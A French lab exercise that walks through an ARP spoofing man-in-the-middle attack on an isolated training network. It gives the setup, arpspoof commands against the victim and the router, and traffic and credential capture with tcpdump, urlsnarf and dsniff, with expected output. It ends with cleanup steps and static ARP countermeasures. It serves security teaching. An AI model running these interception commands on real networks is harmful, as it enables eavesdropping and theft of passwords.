# TP - Attaque ARP Spoofing : Laboratoire Pratique

## 🔧 Configuration Initiale du Réseau

### Topologie

- **RT-01** : Routeur (10.1.0.254/24)
- **SW-01** : Switch (10.1.0.241/24)
- **IT-01** : Machine IT (10.1.0.1/24)
- **RED-01** : Machine Attaquante (10.1.0.100/24)

### Configuration de Base

**📌 RT-01 (Routeur)**

```cisco
en
conf t
hostname RT-01
ip domain-name formation.lab

int f0/0
 ip add 10.1.0.254 255.255.255.0
 ip nat inside
 no shut
 exit

int f0/1
 ip add dhcp
 ip nat outside
 no shut
 exit

ip access-list standard nat_acl
 permit 10.1.0.0 0.0.0.255
 exit

ip nat inside source list nat_acl interface f0/1 overload

end
write memory
```

**📌 SW-01 (Switch)**

```cisco
en
conf t
hostname SW-01
ip domain-name formation.lab

int g0/1
 switchport mode access
 switchport access vlan 1
 no shut
 exit

int g0/2
 switchport mode access
 switchport access vlan 1
 no shut
 exit

int g3/3
 switchport mode access
 switchport access vlan 1
 no shut
 exit

int vlan 1
 ip address 10.1.0.241 255.255.255.0
 no shut
 exit

ip route 0.0.0.0 0.0.0.0 10.1.0.254

end
write memory
```

**📌 IT-01 (Machine Victime)**

```bash
auto eth0
iface eth0 inet static
    address 10.1.0.1
    netmask 255.255.255.0
    gateway 10.1.0.254
    up echo nameserver 8.8.8.8 >> /etc/resolv.conf
```

**📌 RED-01 (Machine Attaquante)**

```bash
auto eth0
iface eth0 inet static
    address 10.1.0.100
    netmask 255.255.255.0
    gateway 10.1.0.254
    up echo nameserver 8.8.8.8 >> /etc/resolv.conf
```

---

## 📋 Table des Matières

1. [État Initial - Comprendre le Réseau](#1-état-initial---comprendre-le-réseau)
2. [Préparation de l'Attaque](#2-préparation-de-lattaque)
3. [Lancement de l'Attaque](#3-lancement-de-lattaque)
4. [Vérification et Analyse](#4-vérification-et-analyse)
5. [Nettoyage et Retour à la Normale](#5-nettoyage-et-retour-à-la-normale)
6. [Protection et Contre-mesures](#6-protection-et-contre-mesures)

---

## 1. État Initial - Comprendre le Réseau

### 📸 Capturer l'État AVANT l'Attaque

#### Sur IT-01

```bash
# Voir ma propre adresse MAC
ip addr show eth0 | grep ether
# Résultat exemple: link/ether aa:bb:cc:11:22:33

# Voir la table ARP
arp -n
# Sauvegarder dans un fichier
arp -n > /tmp/arp_before.txt

# Tester la connectivité
ping -c 2 1.1.1.1
```

#### Sur RED-01

```bash
# Voir ma propre adresse MAC
ip addr show eth0 | grep ether
# Résultat exemple: link/ether aa:bb:cc:44:55:66

# Voir la table ARP
arp -n > /tmp/arp_before.txt
```

#### Sur RT-01

```cisco
! Voir la table ARP du routeur
show ip arp
! Sauvegarder l'output pour comparaison
```

### 📝 Ce que Vous Devez Noter

| Machine      | IP         | Adresse MAC       |
| ------------ | ---------- | ----------------- |
| IT-01        | 10.1.0.1   | aa:bb:cc:11:22:33 |
| RED-01       | 10.1.0.100 | aa:bb:cc:44:55:66 |
| RT-01 (f0/0) | 10.1.0.254 | ca:01:23:45:67:89 |

---

## 2. Préparation de l'Attaque

### 🔓 Activer le Forwarding IP sur RED-01

```bash
# Vérifier l'état actuel (0 = désactivé, 1 = activé)
cat /proc/sys/net/ipv4/ip_forward

# Activer le forwarding (normalement déjà activé)
sysctl -w net.ipv4.ip_forward=1

# Vérifier que c'est activé
sysctl net.ipv4.ip_forward
```

> **⚡ Pourquoi c'est nécessaire ?**
>
> - **Sans forwarding** : Les paquets interceptés sont bloqués → connexion coupée
> - **Avec forwarding** : Les paquets sont relayés → connexion maintenue + interception

---

## 3. Lancement de l'Attaque

### 🚀 Ouvrir 4 Terminaux sur RED-01

#### Terminal 1 - Empoisonner IT-01

```bash
# Dire à IT-01 que JE SUIS le routeur
arpspoof -i eth0 -t 10.1.0.1 10.1.0.254
```

> **📍 Ce qui se passe :**
>
> ```
> Toutes les 2 secondes, envoie à IT-01:
> "ARP Reply: 10.1.0.254 is-at [MAC de RED-01]"
> ```

**Output attendu :**

```
aa:bb:cc:44:55:66 ca:01:23:45:67:89 0806 42: arp reply 10.1.0.254 is-at aa:bb:cc:44:55:66
aa:bb:cc:44:55:66 ca:01:23:45:67:89 0806 42: arp reply 10.1.0.254 is-at aa:bb:cc:44:55:66
[répète continuellement...]
```

#### Terminal 2 - Empoisonner RT-01

```bash
# Dire au routeur que JE SUIS IT-01
arpspoof -i eth0 -t 10.1.0.254 10.1.0.1
```

**Output attendu :**

```
aa:bb:cc:44:55:66 aa:bb:cc:11:22:33 0806 42: arp reply 10.1.0.1 is-at aa:bb:cc:44:55:66
[répète continuellement...]
```

#### Terminal 3 - Capturer le Trafic

```bash
# Voir tout le trafic de IT-01
tcpdump -i eth0 -n host 10.1.0.1 -v

# Ou sauvegarder dans un fichier
tcpdump -i eth0 -n host 10.1.0.1 -w /tmp/capture.pcap
```

#### Terminal 4 - Analyser en Temps Réel

```bash
# Option 1: Voir les URLs visitées
urlsnarf -i eth0

# Option 2: Voir les mots de passe (HTTP seulement)
dsniff -i eth0

# Option 3: Voir tout le trafic de manière lisible
tcpdump -i eth0 -A -s 0 'tcp port 80'
```

---

## 4. Vérification et Analyse

### ✅ Sur IT-01 - Vérifier que l'Attaque Fonctionne

```bash
# Voir la table ARP PENDANT l'attaque
arp -n

# Comparer avec avant
diff /tmp/arp_before.txt <(arp -n)
```

**🔴 Résultat AVANT l'attaque :**

```
Address         HWtype  HWaddress           Flags Mask  Iface
10.1.0.254      ether   ca:01:23:45:67:89   C           eth0
```

**🔴 Résultat PENDANT l'attaque :**

```
Address         HWtype  HWaddress           Flags Mask  Iface
10.1.0.254      ether   aa:bb:cc:44:55:66   C           eth0
                        ^^^ MAC de RED-01!
```

### 🌐 Générer du Trafic sur IT-01

```bash
# Test 1: Ping
ping -c 5 1.1.1.1

# Test 2: HTTP non chiffré
curl http://example.com
curl http://neverssl.com

# Test 3: Télécharger un fichier
wget http://www.google.com/robots.txt

# Test 4: DNS lookup
nslookup google.com
```

### 👁 Ce que Vous Devez Voir sur RED-01

**Dans Terminal 3 (tcpdump) :**

```
10.1.0.1 > 8.8.8.8: ICMP echo request, id 1234, seq 1
8.8.8.8 > 10.1.0.1: ICMP echo reply, id 1234, seq 1
10.1.0.1.45678 > 93.184.216.34.80: Flags [S], seq 123456789
```

**Dans Terminal 4 (urlsnarf) :**

```
10.1.0.1 - - [Date] "GET http://example.com/ HTTP/1.1" - - "-" "curl/7.68.0"
10.1.0.1 - - [Date] "GET http://neverssl.com/ HTTP/1.1" - - "-" "curl/7.68.0"
```

---

## 5. Nettoyage et Retour à la Normale

### 🛑 Arrêter l'Attaque

```bash
# Dans Terminal 1 et 2: Appuyer sur Ctrl+C pour arrêter arpspoof
Ctrl+C
```

### 🧹 Nettoyer les Tables ARP

#### Sur IT-01

```bash
# Méthode 1: Supprimer l'entrée empoisonnée
arp -d 10.1.0.254

# Méthode 2: Forcer un refresh avec ping
ping -c 1 10.1.0.254

# Méthode 3: Clear complet de la table ARP
ip neigh flush all

# Vérifier que c'est revenu à la normale
arp -n
# La MAC de 10.1.0.254 doit être celle du routeur
```

#### Sur RT-01

```cisco
! Nettoyer l'entrée ARP spécifique
clear ip arp 10.1.0.1

! Ou nettoyer toute la table
clear arp-cache

! Vérifier
show ip arp
```

#### Sur RED-01

```bash
# Désactiver le forwarding (optionnel)
sysctl -w net.ipv4.ip_forward=0
```

---

## 6. Protection et Contre-mesures

### 🛡 Entrées ARP Statiques

#### Sur IT-01

```bash
# Ajouter une entrée ARP statique pour le routeur
arp -s 10.1.0.254 ca:01:23:45:67:89

# Vérifier (note le flag "CM" = permanent)
arp -n
10.1.0.254      ether   ca:01:23:45:67:89   CM          eth0

# Pour rendre permanent au reboot
echo "10.1.0.254 ca:01:23:45:67:89" | tee -a /etc/ethers
```